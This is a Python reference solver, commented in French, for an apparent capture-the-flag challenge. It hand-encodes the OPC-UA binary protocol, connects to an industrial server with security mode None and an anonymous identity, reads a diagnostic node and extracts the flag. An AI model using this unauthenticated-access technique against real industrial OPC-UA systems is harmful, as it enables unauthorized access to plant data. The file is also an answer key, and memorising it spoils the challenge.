#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Solveur de reference — espicore (EspiCore OPC-UA).

100 % stdlib. Encodeur/decodeur OPC-UA binaire forge a la main. Enchaine :
  HEL/ACK -> OpenSecureChannel(#None) -> CreateSession -> ActivateSession(
  AnonymousIdentityToken) -> Read(ns=2;s=MfgDiag, AttributeId 13) -> Variant String.

Usage : python3 solve.py [host] [port]   (defaut 127.0.0.1 4840)
"""

import re
import socket
import struct
import sys
import time

SECURITY_POLICY_NONE = "http://opcfoundation.org/UA/SecurityPolicy#None"
EPOCH_OFFSET_100NS = 11644473600 * 10_000_000


# ------------------------------ encodeurs ---------------------------------

def u8(v):
    return struct.pack("<B", v & 0xFF)


def u16(v):
    return struct.pack("<H", v & 0xFFFF)


def u32(v):
    return struct.pack("<I", v & 0xFFFFFFFF)


def i32(v):
    return struct.pack("<i", v)


def i64(v):
    return struct.pack("<q", v)


def f64(v):
    return struct.pack("<d", v)


def s_string(s):
    if s is None:
        return i32(-1)
    b = s.encode("utf-8")
    return i32(len(b)) + b


def s_bytes(b):
    if b is None:
        return i32(-1)
    return i32(len(b)) + b


def s_datetime(unix_s):
    return i64(int(unix_s * 10_000_000) + EPOCH_OFFSET_100NS)


def nodeid_fourbyte(ident):
    """NodeId FourByte ns=0 : 01 00 <UInt16>."""
    return u8(0x01) + u8(0) + u16(ident)


def nodeid_string(ns, name):
    b = name.encode("utf-8")
    return u8(0x03) + u16(ns) + i32(len(b)) + b


def nodeid_twobyte(ident):
    return u8(0x00) + u8(ident)


def ext_object_null():
    return nodeid_twobyte(0) + u8(0x00)


def request_header(auth_token, handle):
    return (
        auth_token                    # AuthenticationToken (NodeId)
        + s_datetime(time.time())     # Timestamp
        + u32(handle)                 # RequestHandle
        + u32(0)                      # ReturnDiagnostics
        + s_string(None)              # AuditEntryId
        + u32(0)                      # TimeoutHint
        + ext_object_null()           # AdditionalHeader
    )


# ------------------------------ decodeur ----------------------------------

class R:
    def __init__(self, d):
        self.d = d
        self.o = 0

    def raw(self, n):
        v = self.d[self.o:self.o + n]
        if len(v) != n:
            raise ValueError("tronque")
        self.o += n
        return v

    def u8(self):
        return self.raw(1)[0]

    def u16(self):
        return struct.unpack("<H", self.raw(2))[0]

    def u32(self):
        return struct.unpack("<I", self.raw(4))[0]

    def i32(self):
        return struct.unpack("<i", self.raw(4))[0]

    def i64(self):
        return struct.unpack("<q", self.raw(8))[0]

    def f64(self):
        return struct.unpack("<d", self.raw(8))[0]

    def string(self):
        n = self.i32()
        if n == -1:
            return None
        return self.raw(n).decode("utf-8")

    def bytestring(self):
        n = self.i32()
        if n == -1:
            return None
        return self.raw(n)

    def nodeid(self):
        """Renvoie les octets bruts du NodeId (pour re-emission a l'identique)."""
        start = self.o
        enc = self.u8() & 0x3F
        if enc == 0x00:
            self.u8()
        elif enc == 0x01:
            self.u8(); self.u16()
        elif enc == 0x02:
            self.u16(); self.u32()
        elif enc == 0x03:
            self.u16(); self.string()
        elif enc == 0x04:
            self.u16(); self.raw(16)
        elif enc == 0x05:
            self.u16(); self.bytestring()
        else:
            raise ValueError("NodeId enc 0x%02x" % enc)
        return self.d[start:self.o]

    def response_header(self):
        self.i64()          # Timestamp
        self.u32()          # RequestHandle
        status = self.u32() # ServiceResult
        self.u8()           # ServiceDiagnostics (mask 0)
        n = self.i32()      # StringTable
        for _ in range(max(n, 0)):
            self.string()
        self.nodeid(); self.u8()  # AdditionalHeader ExtensionObject
        return status


# ------------------------------ transport ---------------------------------

class Client:
    def __init__(self, host, port):
        self.sock = socket.create_connection((host, port), timeout=10)
        self.host = host
        self.port = port
        self.seq = 0
        self.req_id = 0
        self.channel_id = 0
        self.token_id = 0

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass

    def _recv_exact(self, n):
        buf = b""
        while len(buf) < n:
            chunk = self.sock.recv(n - len(buf))
            if not chunk:
                raise ConnectionError("connexion fermee")
            buf += chunk
        return buf

    def recv_message(self):
        header = self._recv_exact(8)
        mtype = header[0:3].decode("ascii")
        size = struct.unpack_from("<I", header, 4)[0]
        body = self._recv_exact(size - 8)
        return mtype, body

    def send_raw(self, mtype, chunk, payload):
        total = 8 + len(payload)
        self.sock.sendall(mtype.encode() + chunk.encode() + struct.pack("<I", total)
                          + payload)

    def hello(self):
        endpoint = "opc.tcp://%s:%d/EspiCore" % (self.host, self.port)
        body = (u32(0) + u32(65535) + u32(65535) + u32(1 << 20) + u32(0)
                + s_string(endpoint))
        self.send_raw("HEL", "F", body)
        mtype, _ = self.recv_message()
        if mtype != "ACK":
            raise RuntimeError("attendu ACK, recu %s" % mtype)

    def _next(self):
        self.seq += 1
        self.req_id += 1
        return self.seq, self.req_id

    def open_channel(self):
        seq, rid = self._next()
        body = nodeid_fourbyte(446) + (               # OpenSecureChannelRequest
            request_header(nodeid_twobyte(0), rid)
            + u32(0)          # ClientProtocolVersion
            + u32(0)          # RequestType Issue
            + u32(1)          # SecurityMode None
            + s_bytes(None)   # ClientNonce
            + u32(3600000)    # RequestedLifetime
        )
        payload = (
            u32(0)
            + s_string(SECURITY_POLICY_NONE)
            + s_bytes(None) + s_bytes(None)
            + u32(seq) + u32(rid)
            + body
        )
        self.send_raw("OPN", "F", payload)
        mtype, data = self.recv_message()
        if mtype != "OPN":
            raise RuntimeError("attendu OPN, recu %s" % mtype)
        r = R(data)
        r.u32()               # SecureChannelId
        r.string()            # SecurityPolicyUri
        r.bytestring(); r.bytestring()
        r.u32(); r.u32()      # seq, reqid
        r.nodeid()            # TypeId (i=449)
        r.response_header()
        r.u32()               # ServerProtocolVersion
        self.channel_id = r.u32()   # ChannelId
        self.token_id = r.u32()     # TokenId

    def _send_msg(self, type_id_bytes, body):
        seq, rid = self._next()
        payload = (
            u32(self.channel_id) + u32(self.token_id)
            + u32(seq) + u32(rid)
            + type_id_bytes + body
        )
        self.send_raw("MSG", "F", payload)
        mtype, data = self.recv_message()
        if mtype != "MSG":
            raise RuntimeError("attendu MSG, recu %s" % mtype)
        r = R(data)
        r.u32()          # SecureChannelId
        r.u32()          # TokenId
        r.u32()          # SequenceNumber
        r.u32()          # RequestId
        return r

    def create_session(self):
        app_desc = (
            s_string("urn:espilon:solver") + s_string("urn:espilon:solver")
            + u8(0x02) + s_string("en") + s_string("EspiSolver")  # ApplicationName
            + u32(1)                # ApplicationType Client
            + s_string(None) + s_string(None) + i32(0)
        )
        body = (
            request_header(nodeid_twobyte(0), 0)
            + app_desc
            + s_string(None)                                  # ServerUri
            + s_string("opc.tcp://%s:%d/EspiCore" % (self.host, self.port))
            + s_string("EspiSession")                         # SessionName
            + s_bytes(b"\x00" * 32)                           # ClientNonce
            + s_bytes(None)                                   # ClientCertificate
            + f64(600000.0)                                   # RequestedSessionTimeout
            + u32(1 << 20)                                    # MaxResponseMessageSize
        )
        r = self._send_msg(nodeid_fourbyte(459), body)
        r.nodeid()                    # TypeId (i=462)
        status = r.response_header()
        if status != 0:
            raise RuntimeError("CreateSession status 0x%08x" % status)
        r.nodeid()                    # SessionId
        auth = r.nodeid()             # AuthenticationToken (a re-emettre tel quel)
        self.auth_token = auth
        return auth

    def activate_session(self):
        # UserIdentityToken = ExtensionObject(AnonymousIdentityToken i=321)
        anon_body = s_string("anonymous")             # PolicyId
        ext = nodeid_fourbyte(321) + u8(0x01) + s_bytes(anon_body)
        body = (
            request_header(self.auth_token, 0)
            + s_string(None) + s_bytes(None)          # ClientSignature (Algo, Sig)
            + i32(0)                                   # ClientSoftwareCertificates
            + i32(0)                                   # LocaleIds
            + ext                                      # UserIdentityToken
            + s_string(None) + s_bytes(None)          # UserTokenSignature
        )
        r = self._send_msg(nodeid_fourbyte(465), body)
        r.nodeid()                    # TypeId (i=468)
        status = r.response_header()
        if status != 0:
            raise RuntimeError("ActivateSession status 0x%08x" % status)

    def read_mfgdiag(self):
        read_value_id = (
            nodeid_string(2, "MfgDiag")   # NodeId
            + u32(13)                     # AttributeId Value
            + s_string(None)              # IndexRange
            + u16(0) + s_string(None)     # DataEncoding (QualifiedName null)
        )
        body = (
            request_header(self.auth_token, 0)
            + f64(0.0)                    # MaxAge
            + u32(3)                      # TimestampsToReturn Neither
            + i32(1) + read_value_id      # NodesToRead[1]
        )
        r = self._send_msg(nodeid_fourbyte(631), body)
        r.nodeid()                        # TypeId (i=634)
        status = r.response_header()
        if status != 0:
            raise RuntimeError("Read status 0x%08x" % status)
        n = r.i32()                       # Results count
        if n < 1:
            raise RuntimeError("aucun resultat")
        mask = r.u8()                     # DataValue EncodingMask
        if not (mask & 0x01):
            raise RuntimeError("DataValue sans Value (mask=0x%02x)" % mask)
        vtype = r.u8()                    # Variant EncodingMask
        if (vtype & 0x3F) != 12:
            raise RuntimeError("Variant non-String (type=%d)" % vtype)
        length = r.i32()
        return r.raw(length).decode("utf-8")


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 4840

    c = Client(host, port)
    try:
        c.hello()
        c.open_channel()
        c.create_session()
        c.activate_session()
        value = c.read_mfgdiag()
    finally:
        c.close()

    m = re.search(r"[A-Za-z0-9_]+\{[^}]*\}", value)
    flag = m.group(0) if m else value
    print(flag)
    return 0 if m else 1


if __name__ == "__main__":
    sys.exit(main())
